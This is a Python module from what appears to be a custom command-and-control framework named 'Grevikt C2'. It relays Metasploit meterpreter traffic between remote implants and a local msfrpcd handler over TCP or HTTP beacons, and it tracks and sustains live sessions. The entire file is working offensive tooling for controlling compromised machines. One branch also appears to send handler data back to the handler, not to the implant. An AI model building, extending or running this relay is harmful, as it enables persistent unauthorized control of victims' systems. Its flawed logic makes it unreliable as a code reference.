"""Server-side relay: bridges Grevikt C2 channel ↔ msfrpcd handler socket."""

import asyncio
from .msf_manager import MSFTunnelSession, active_tunnels


MSFDATA_MAX_BATCH = 16 * 1024   # 16 KB per HTTP beacon response
_http_msf_pending: dict[str, asyncio.Queue] = {}  # session_id → Queue[bytes]


def get_http_pending(session_id: str) -> asyncio.Queue | None:
    return _http_msf_pending.get(session_id)


def set_http_pending(session_id: str) -> asyncio.Queue:
    q = asyncio.Queue()
    _http_msf_pending[session_id] = q
    return q


def clear_http_pending(session_id: str):
    _http_msf_pending.pop(session_id, None)


def build_msfdata_frame(data: bytes) -> bytes:
    return f"<<<MSFDATA:{len(data)}>>>\n".encode() + data + b"<<<END>>>\n"


async def drain_http_pending(session_id: str, max_bytes: int = MSFDATA_MAX_BATCH) -> bytes:
    """Drain pending MSFDATA frames for HTTP beacon response."""
    q = _http_msf_pending.get(session_id)
    if not q:
        return b""
    out = b""
    while not q.empty() and len(out) < max_bytes:
        chunk = q.get_nowait()
        out += build_msfdata_frame(chunk)
    return out


async def _detect_msf_session(tunnel: "MSFTunnelSession", grevikt_session_id: str,
                              pre_existing_ids: set = None):
    """After meterpreter connects, poll session.list to find and record the MSF session ID."""
    from .msf_manager import rpc as _rpc
    known_before = pre_existing_ids or set()
    await asyncio.sleep(1.5)
    for _ in range(20):  # up to ~20s of polling
        try:
            result = await _rpc("session.list")
            sess_map = result if isinstance(result, dict) else {}
            new_ids = [int(k) for k in sess_map if int(k) not in known_before]
            if new_ids:
                tunnel.msf_session_id = max(new_ids)
        except Exception:
            pass
        if tunnel.msf_session_id is not None:
            break
        await asyncio.sleep(1)
    try:
        from .state import broadcast_live
        await broadcast_live({
            "type": "msf_status",
            "session_id": grevikt_session_id,
            "status": "running",
            "msf_session_id": tunnel.msf_session_id,
        })
    except Exception:
        pass


async def _relay_cleanup(tunnel: "MSFTunnelSession", session_id: str, msf_writer):
    """Close the handler socket and broadcast 'stopped'."""
    try:
        msf_writer.close()
        await msf_writer.wait_closed()
    except Exception:
        pass
    if tunnel.status != "stopped":
        tunnel.status = "stopped"
    active_tunnels.pop(session_id, None)
    clear_http_pending(session_id)
    try:
        from .state import broadcast_live
        await broadcast_live({
            "type": "msf_status",
            "session_id": session_id,
            "status": "stopped",
        })
    except Exception:
        pass
    print(f"[msf_relay] tunnel for {session_id} cleaned up")


async def _session_monitor(tunnel: "MSFTunnelSession", session_id: str,
                           msf_reader, msf_writer):
    """
    Keeps the TLV pipe alive after the initial relay gather() exits.
    Runs two tasks:
      - implant→msf: drain recv_queue → write to msf_writer (handler socket)
      - msf→implant: read msf_reader → put in pending queue / tcp writer
    Watches MSF session.list every 5s; exits when the session dies or tunnel is stopped.
    """
    from .msf_manager import rpc as _rpc
    is_http = session_id in _http_msf_pending

    async def keep_implant_to_msf():
        while tunnel.status == "running":
            try:
                tlv = await asyncio.wait_for(tunnel.recv_queue.get(), timeout=1.0)
            except asyncio.TimeoutError:
                continue
            except asyncio.CancelledError:
                break
            if not tlv:
                break
            try:
                msf_writer.write(tlv)
                await msf_writer.drain()
            except Exception as exc:
                print(f"[msf_relay] monitor implant→msf write error: {exc}")
                break

    async def keep_msf_to_implant():
        while tunnel.status == "running":
            try:
                data = await asyncio.wait_for(msf_reader.read(8192), timeout=1.0)
            except asyncio.TimeoutError:
                continue
            except asyncio.CancelledError:
                break
            except Exception:
                break
            if not data:
                # Handler sent EOF — stop reading but keep implant→msf alive
                print(f"[msf_relay] monitor msf→implant: handler EOF for {session_id}")
                break
            if is_http:
                pending_q = _http_msf_pending.get(session_id)
                if pending_q:
                    await pending_q.put(data)
            else:
                frame = build_msfdata_frame(data)
                try:
                    msf_writer.write(frame)
                    await msf_writer.drain()
                except Exception:
                    break

    async def session_watchdog():
        while tunnel.status == "running":
            await asyncio.sleep(5)
            if tunnel.msf_session_id is None:
                break
            try:
                result = await _rpc("session.list")
                if str(tunnel.msf_session_id) not in (result or {}):
                    print(f"[msf_relay] MSF session {tunnel.msf_session_id} gone — stopping tunnel")
                    tunnel.status = "stopped"
                    break
            except Exception:
                pass

    await asyncio.gather(
        keep_implant_to_msf(),
        keep_msf_to_implant(),
        session_watchdog(),
        return_exceptions=True,
    )

    await _relay_cleanup(tunnel, session_id, msf_writer)


async def msf_relay_loop(tunnel: MSFTunnelSession, grevikt_writer, session_id: str,
                         pre_existing_msf_ids: set = None):
    """
    Relay between the Grevikt C2 writer (→ implant) and the local msfrpcd handler socket.
    tunnel.recv_queue receives raw TLV bytes from the implant (MSFX frames).
    grevikt_writer is an asyncio.StreamWriter or HTTP-pending queue depending on transport.
    """
    is_http = session_id in _http_msf_pending

    # Order matters. MSF's handler sends its 387-byte greeting the moment the
    # socket is accepted, and meterpreter waits for that greeting. So: wait
    # until the stage has started on the target (the implant reports "running"
    # after it accepts meterpreter's connection), then dial the handler. If we
    # dial first, MSF closes the idle connection before the stage is ready —
    # that was the handler_eof.
    waited = 0.0
    while tunnel.status == "starting" and waited < 180:
        await asyncio.sleep(0.25)
        waited += 0.25
    if tunnel.status != "running":
        print(f"[msf_relay] stage did not start, giving up sid={session_id}")
        tunnel.status = "error"
        return
    try:
        msf_reader, msf_writer = await asyncio.wait_for(
            asyncio.open_connection("127.0.0.1", tunnel.msf_handler_port),
            timeout=15,
        )
        print(f"[msf_relay] connected to msfrpcd handler on port {tunnel.msf_handler_port}")
    except Exception as e:
        print(f"[msf_relay] failed to connect to handler: {e}")
        tunnel.status = "error"
        return

    m2i_reason = ["ok"]
    i2m_reason = ["ok"]

    async def msf_to_implant():
        """Read TLV from msfrpcd → send MSFDATA frame to implant."""
        try:
            while tunnel.status in ("starting", "running"):
                try:
                    data = await asyncio.wait_for(msf_reader.read(8192), timeout=0.1)
                except asyncio.TimeoutError:
                    continue
                if not data:
                    m2i_reason[0] = "handler_eof"
                    break
                if tunnel.status == "starting":
                    tunnel.status = "running"
                    asyncio.create_task(_detect_msf_session(
                        tunnel, session_id, pre_existing_msf_ids or set()))
                if is_http:
                    pending_q = _http_msf_pending.get(session_id)
                    if pending_q:
                        await pending_q.put(data)
                else:
                    frame = build_msfdata_frame(data)
                    try:
                        grevikt_writer.write(frame)
                        await grevikt_writer.drain()
                    except Exception as exc:
                        m2i_reason[0] = f"tcp_write:{exc}"
                        break
        except asyncio.CancelledError:
            m2i_reason[0] = "cancelled"
        except Exception as exc:
            m2i_reason[0] = f"exception:{exc}"
        finally:
            print(f"[msf_relay] msf→implant exited ({m2i_reason[0]}) sid={session_id}")

    async def implant_to_msf():
        """Read TLV from recv_queue (populated by MSFX handler) → write to msfrpcd."""
        try:
            while tunnel.status in ("starting", "running"):
                try:
                    tlv = await asyncio.wait_for(tunnel.recv_queue.get(), timeout=0.1)
                except asyncio.TimeoutError:
                    continue
                if not tlv:
                    i2m_reason[0] = "empty_tlv"
                    break
                try:
                    msf_writer.write(tlv)
                    await msf_writer.drain()
                except Exception as exc:
                    i2m_reason[0] = f"write:{exc}"
                    break
        except asyncio.CancelledError:
            i2m_reason[0] = "cancelled"
        except Exception as exc:
            i2m_reason[0] = f"exception:{exc}"
        finally:
            print(f"[msf_relay] implant→msf exited ({i2m_reason[0]}) sid={session_id}")

    await asyncio.gather(msf_to_implant(), implant_to_msf())

    print(f"[msf_relay] initial gather done sid={session_id} "
          f"msf_session={tunnel.msf_session_id} status={tunnel.status}")

    # IMPORTANT: only close msf_writer if there is no established MSF session.
    # Closing it while a meterpreter session is alive severs the TLV transport and
    # kills the session. Instead, hand off to _session_monitor which keeps both
    # directions alive and closes the writer only after the session actually dies.
    if tunnel.msf_session_id is not None and tunnel.status not in ("stopped", "error"):
        print(f"[msf_relay] MSF session {tunnel.msf_session_id} alive — "
              f"handing off to session monitor for {session_id}")
        tunnel.status = "running"
        asyncio.create_task(_session_monitor(tunnel, session_id, msf_reader, msf_writer))
        return

    await _relay_cleanup(tunnel, session_id, msf_writer)
